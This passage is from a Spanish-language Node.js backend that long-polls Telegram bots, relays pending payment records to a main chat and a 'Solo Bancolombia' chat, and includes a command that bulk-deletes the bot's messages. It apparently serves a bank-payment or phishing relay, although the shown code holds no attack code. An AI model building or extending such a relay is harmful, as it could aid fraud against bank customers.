                            body: JSON.stringify({ chat_id: meta.chat_id, message_id: messageId })
                        });
                        const data = await r.json();
                        if (data.ok) {
                            borradosOk++;
                            mensajesEnviados.delete(messageId);
                        } else {
                            borradosFail++;
                            if (data.description && (
                                data.description.includes('message to delete not found') ||
                                data.description.includes("message can't be deleted")
                            )) {
                                mensajesEnviados.delete(messageId);
                            }
                        }
                    } catch {
                        borradosFail++;
                    }
                    await new Promise(r => setTimeout(r, 40));
                }

                pagosPendientes.clear();

                await responder(
                    `🗑️ <b>HISTORIAL BORRADO</b>\n\n` +
                    `📦 Registros eliminados: <b>${cantidadRegistros}</b>\n` +
                    `💬 Mensajes del bot borrados: <b>${borradosOk}</b>\n` +
                    `⚠️ No se pudieron borrar: <b>${borradosFail}</b>\n` +
                    `<i>(Los mensajes con más de 48h o escritos por humanos no se pueden borrar por API)</i>\n` +
                    `🕒 ${new Date().toLocaleString('es-CO', { timeZone: 'America/Bogota' })}`
                );
                return;
            }
        }
    } catch (err) {
        console.error("Error procesando update:", err);
    }
}

// ============================================================
// 🔄 POLLING DE TELEGRAM (ANTI-CONFLICT)
// ============================================================
const lastUpdateIdPorToken = {};
const pollingActivo = {};
const conflictosSeguidos = {};

function dormir(ms) { return new Promise(r => setTimeout(r, ms)); }

async function iniciarPollingToken(tokenBot, etiqueta) {
    if (!tokenBot) {
        console.error(`❌ Token no configurado para polling (${etiqueta})`);
        return;
    }
    if (pollingActivo[tokenBot]) {
        console.log(`⚠️ Polling ${etiqueta} ya activo, ignorando duplicado`);
        return;
    }

    pollingActivo[tokenBot] = true;
    conflictosSeguidos[tokenBot] = 0;
    lastUpdateIdPorToken[tokenBot] = 0;

    try {
        await fetch(`https://api.telegram.org/bot${tokenBot}/deleteWebhook`);
        console.log(`✅ Webhook eliminado (${etiqueta}, usando polling)`);
    } catch (e) {
        console.error(`Error eliminando webhook (${etiqueta}):`, e.message);
    }

    console.log(`🔄 Polling de Telegram iniciado (${etiqueta})`);

    while (pollingActivo[tokenBot]) {
        try {
            const offset = lastUpdateIdPorToken[tokenBot] + 1;
            const url = `https://api.telegram.org/bot${tokenBot}/getUpdates?timeout=30&offset=${offset}`;
            const r = await fetch(url);
            const data = await r.json();

            if (data.ok && Array.isArray(data.result)) {
                conflictosSeguidos[tokenBot] = 0;
                for (const update of data.result) {
                    lastUpdateIdPorToken[tokenBot] = update.update_id;
                    try {
                        await procesarUpdate(update, tokenBot);
                    } catch (e) {
                        console.error(`Error procesando update (${etiqueta}):`, e.message);
                    }
                }
            } else if (!data.ok) {
                const desc = String(data.description || '');

                if (desc.includes('Conflict')) {
                    conflictosSeguidos[tokenBot]++;
                    const n = conflictosSeguidos[tokenBot];
                    if (n === 1 || n % 5 === 0) {
                        console.log(`⚠️ Conflict ${etiqueta} (#${n}). Reintentando en 2s...`);
                    }
                    await dormir(2000);
                } else if (desc.includes('Unauthorized') || desc.includes('Not Found')) {
                    console.error(`❌ Token ${etiqueta} inválido o bot eliminado: ${desc}`);
                    pollingActivo[tokenBot] = false;
                    return;
                } else {
                    console.error(`Polling ${etiqueta} error: ${desc}`);
                    await dormir(3000);
                }
            }
        } catch (e) {
            console.error(`Error en polling (${etiqueta}):`, e.message);
            await dormir(3000);
        }
    }

    console.log(`🛑 Polling ${etiqueta} detenido`);
}

// ============================================================
// 🩺 RUTAS DE MONITOREO
// ============================================================
app.get('/', (req, res) => {
    res.status(200).json({ status: 'ok', service: 'backvenecol-scss', timestamp: new Date().toISOString() });
});

app.get('/health', (req, res) => {
    res.status(200).json({ status: 'ok' });
});

// ============================================================
// 🚀 ARRANQUE
// ============================================================
const PORT = process.env.PORT || 5000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`🚀 Backend en puerto ${PORT}`);
    console.log(`👀 Chat principal: ${CHAT_ID}`);
    console.log(`🎯 Chat especial (Solo Bancolombia): ${CHAT_ID_ESPECIAL}`);

    iniciarPollingToken(TELEGRAM_TOKEN, 'principal');

    if (TELEGRAM_TOKEN_ESPECIAL && TELEGRAM_TOKEN_ESPECIAL !== TELEGRAM_TOKEN) {
        setTimeout(() => {
            iniciarPollingToken(TELEGRAM_TOKEN_ESPECIAL, 'especial');
        }, 1500);
    }
});
